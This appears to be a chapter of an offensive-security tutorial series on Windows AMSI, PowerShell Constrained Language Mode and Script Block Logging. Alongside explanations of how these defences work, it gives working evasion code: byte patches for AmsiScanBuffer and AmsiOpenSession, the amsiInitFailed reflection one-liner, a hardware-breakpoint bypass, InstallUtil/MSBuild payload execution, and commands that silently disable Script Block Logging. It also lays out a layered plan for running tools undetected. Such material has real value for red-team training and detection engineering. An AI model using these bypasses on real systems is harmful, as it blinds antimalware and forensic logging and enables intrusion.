# 10 - AMSI & Script-Level Defenses

## What Is AMSI?

AMSI (Antimalware Scan Interface) is a Windows API that lets applications send content to the installed antimalware product for scanning before execution. It's the reason obfuscated PowerShell gets caught - AMSI sees the deobfuscated version.

## How AMSI Works

```
User types: powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYw...

1. PowerShell decodes the base64
2. PowerShell deobfuscates the script
3. BEFORE executing, PowerShell calls AMSI:
   AmsiScanBuffer(deobfuscated_script, length, ...)
4. AMSI passes the content to the antimalware provider (Defender/EDR)
5. Antimalware scans and returns: AMSI_RESULT_DETECTED or AMSI_RESULT_CLEAN
6. If detected → PowerShell blocks execution
   If clean → PowerShell executes the script
```

The critical insight: AMSI scans the **final, deobfuscated content**. All the encoding and obfuscation you applied has already been undone by the script engine before AMSI sees it.

## AMSI Integration Points

AMSI isn't just for PowerShell - it's integrated into multiple components:

```
PowerShell      → scans script blocks before execution
VBScript/JScript → scans scripts via Windows Script Host
.NET (4.8+)     → scans Assembly.Load() content
Office VBA      → scans macro code before execution
JavaScript (Edge) → scans JS before execution (limited)
```

## The AMSI Scan Flow

```c
// Simplified AMSI flow inside PowerShell

// 1. Initialize AMSI context (once, at PowerShell startup)
HAMSICONTEXT amsiContext;
AmsiInitialize(L"PowerShell", &amsiContext);

// 2. Open a session (per script execution)
HAMSISESSION amsiSession;
AmsiOpenSession(amsiContext, &amsiSession);

// 3. Scan the content
AMSI_RESULT result;
AmsiScanBuffer(amsiContext, scriptContent, contentLength, 
               L"script_name", amsiSession, &result);

// 4. Check result
if (result >= AMSI_RESULT_DETECTED) {
    // Block execution - malware detected
    printf("This script contains malicious content.\n");
} else {
    // Allow execution
    ExecuteScript(scriptContent);
}

// 5. Cleanup
AmsiCloseSession(amsiContext, amsiSession);
AmsiUninitialize(amsiContext);
```

The key functions in `amsi.dll`:
- `AmsiInitialize` - creates an AMSI context
- `AmsiOpenSession` - opens a scan session
- `AmsiScanBuffer` - sends content for scanning (this is the main target for bypass)
- `AmsiScanString` - string variant of ScanBuffer
- `AmsiCloseSession` - closes session
- `AmsiUninitialize` - cleanup

## AMSI Bypass Techniques

### 1. Patching AmsiScanBuffer

The most common bypass. Patch `AmsiScanBuffer` in memory to always return clean:

```c
// AmsiScanBuffer is in amsi.dll, loaded in the PowerShell process

// Patch it to return E_INVALIDARG immediately
// This makes AMSI think the scan failed, and PowerShell skips it

void *pAmsiScanBuffer = GetProcAddress(GetModuleHandle("amsi.dll"), "AmsiScanBuffer");

DWORD old;
VirtualProtect(pAmsiScanBuffer, 6, PAGE_EXECUTE_READWRITE, &old);

// Write: mov eax, 0x80070057 (E_INVALIDARG); ret
// Bytes: B8 57 00 07 80 C3
BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
memcpy(pAmsiScanBuffer, patch, sizeof(patch));

VirtualProtect(pAmsiScanBuffer, 6, old, &old);
```

**In PowerShell (reflection-based):**
```powershell
# Get AmsiScanBuffer address via reflection
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$f = $a.GetField('amsiInitFailed','NonPublic,Static')
$f.SetValue($null,$true)
```

This sets an internal flag `amsiInitFailed` to `true`, making PowerShell think AMSI failed to initialize and skip all scans.

### 2. Patching AmsiOpenSession

Instead of patching ScanBuffer, patch OpenSession to fail:

```c
void *pAmsiOpenSession = GetProcAddress(GetModuleHandle("amsi.dll"), "AmsiOpenSession");
DWORD old;
VirtualProtect(pAmsiOpenSession, 3, PAGE_EXECUTE_READWRITE, &old);

// xor eax, eax; ret (return STATUS_SUCCESS but with no valid session)
BYTE patch[] = { 0x31, 0xC0, 0xC3 };
memcpy(pAmsiOpenSession, patch, sizeof(patch));

VirtualProtect(pAmsiOpenSession, 3, old, &old);
```

### 3. Unhooking amsi.dll

Load a clean copy of amsi.dll and overwrite the patched version:

```c
// Same unhooking technique as ntdll, but for amsi.dll
HANDLE hFile = CreateFile("C:\\Windows\\System32\\amsi.dll", GENERIC_READ, 
                          FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
// ... map, find .text section, overwrite ...
```

Wait - this doesn't help. EDR patches amsi.dll, and you want to bypass AMSI, not restore EDR's hooks. The typical flow is:
1. You patch AMSI → bypass it
2. EDR detects the patch → alerts

So patching AMSI is detected. Hardware breakpoint bypass is stealthier.

### 4. Hardware Breakpoint Bypass

Use hardware breakpoints to intercept AMSI without modifying memory:

```c
// Set DR0 to break on AmsiScanBuffer
CONTEXT ctx;
ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
GetThreadContext(GetCurrentThread(), &ctx);
ctx.Dr0 = (DWORD64)GetProcAddress(GetModuleHandle("amsi.dll"), "AmsiScanBuffer");
ctx.Dr7 = 0x1;  // Enable DR0
SetThreadContext(GetCurrentThread(), &ctx);

// Exception handler modifies the result and skips the function
AddVectoredExceptionHandler(1, [](EXCEPTION_POINTERS *ep) -> LONG {
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP &&
        ep->ContextRecord->Rip == (DWORD64)amsiScanBuffer) {
        // Set result to AMSI_RESULT_CLEAN
        ep->ContextRecord->Rax = S_OK;
        // Set the output parameter (result) to clean
        *(DWORD*)(ep->ContextRecord->R9) = 0;  // AMSI_RESULT_CLEAN
        // Skip to return
        ep->ContextRecord->Rip = *(DWORD64*)ep->ContextRecord->Rsp;
        ep->ContextRecord->Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
});
```

**Advantages:**
- No memory modification - EDR integrity checks see clean amsi.dll
- Hardware breakpoints are per-thread, not visible in the process's memory

### 5. Forcing AMSI Initialization Failure

Corrupt the AMSI context before it initializes:

```c
// If amsi.dll isn't loaded yet, preload it with a broken context
// Or hook AmsiInitialize to return failure
```

### 6. AMSI Provider Manipulation

AMSI is a broker - it passes scans to registered providers (Defender, EDR). You can deregister the provider:

```
Registry: HKLM\SOFTWARE\Microsoft\AMSI\Providers\{GUID}
Delete the EDR's AMSI provider GUID → no provider to scan → everything passes
```

Requires admin privileges and is very noisy.

## Constrained Language Mode (CLM)

PowerShell's Constrained Language Mode restricts what PowerShell can do:

```
Full Language Mode:
  ✓ Add-Type (compile and load C# code)
  ✓ New-Object -ComObject (COM objects)
  ✓ Reflection (access .NET internals)
  ✓ Arbitrary .NET types
  ✓ Custom classes
  ✓ XAML workflows

Constrained Language Mode:
  ✗ Add-Type - blocked
  ✗ COM objects - blocked
  ✗ Reflection - blocked
  ✗ Unapproved .NET types - blocked
  ✗ Custom classes - blocked
  ✗ XAML - blocked
  ✓ Basic cmdlets only
```

### Checking Language Mode

```powershell
$ExecutionContext.SessionState.LanguageMode
# Returns: FullLanguage or ConstrainedLanguage
```

### How CLM Is Enforced

CLM is typically enforced via **AppLocker** or **WDAC (Windows Defender Application Control)**:

```
AppLocker policy:
  Allow signed scripts from trusted publishers
  All other scripts → Constrained Language Mode
  
Result: your unsigned PowerShell scripts run in CLM
        system scripts (signed by Microsoft) run in Full mode
```

### CLM Bypass

**1. Use a PowerShell version without CLM (downgrade attack):**
```powershell
# PowerShell v2 doesn't support CLM
powershell.exe -Version 2 -Command "..."
# Only works if .NET 2.0/3.5 is installed (often removed on hardened systems)
```

**2. Find a writable directory allowed by AppLocker:**
AppLocker rules often allow execution from certain paths. If you can write to an allowed path, your scripts run in Full Language Mode.

```
Common writable+allowed paths:
  C:\Windows\Temp
  C:\Windows\Tasks
  C:\Windows\tracing
```

**3. Use compiled tools instead:**
CLM restricts PowerShell, not compiled executables. Use C# tools (Rubeus, Seatbelt) instead of PowerShell equivalents.

**4. InstallUtil/MSBuild bypass:**
Use trusted Microsoft binaries to execute code:
```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false payload.exe
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.csproj
```

## Script Block Logging

Even with AMSI bypassed, PowerShell logs script blocks to the Event Log via ETW:

```
Event ID 4104: Script Block Logging
Logs the FULL deobfuscated script content

Event ID 4103: Module Logging
Logs cmdlet invocations and their parameters
```

These logs persist on disk in `PowerShell-Operational.evtx` and are invaluable for forensics. Bypassing AMSI stops real-time detection, but the script is still logged.

**Disabling Script Block Logging:**

```powershell
# Via registry (requires admin)
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 0

# Via reflection (bypasses without admin)
$settings = [Ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings','NonPublic,Static').GetValue($null)
$settings['ScriptBlockLogging'] = @{'EnableScriptBlockLogging' = 0}
```

## Putting It All Together

To run PowerShell-based tools undetected, you need to bypass multiple layers:

```
Layer 1: AMSI              → Patch AmsiScanBuffer or use hardware breakpoints
Layer 2: CLM               → Downgrade, allowed path, or use compiled tools
Layer 3: Script Block Log  → Disable via reflection or registry
Layer 4: ETW               → Patch EtwEventWrite
Layer 5: EDR hooks         → Syscalls or unhooking for any native calls
```

This is why many operators have shifted from PowerShell to compiled C#/.NET tools or even C/C++ - fewer layers to bypass.

---

## Key Takeaways

1. AMSI scans deobfuscated content before execution - encoding and obfuscation alone don't help
2. AMSI is integrated into PowerShell, .NET, VBScript, and Office VBA
3. Patching AmsiScanBuffer is the most common bypass but is detectable via integrity checks
4. Hardware breakpoint bypasses avoid memory modification detection
5. CLM restricts PowerShell's dangerous features - bypass by downgrading, using allowed paths, or switching to compiled tools
6. Script Block Logging persists script content to disk even with AMSI bypassed
7. The layered defenses around PowerShell are why offensive tooling has shifted toward compiled languages

---

[← Previous: 09 - ETW](09-etw.md) | [Next: 11 - Shellcode & Loaders →](11-shellcode-and-loaders.md)
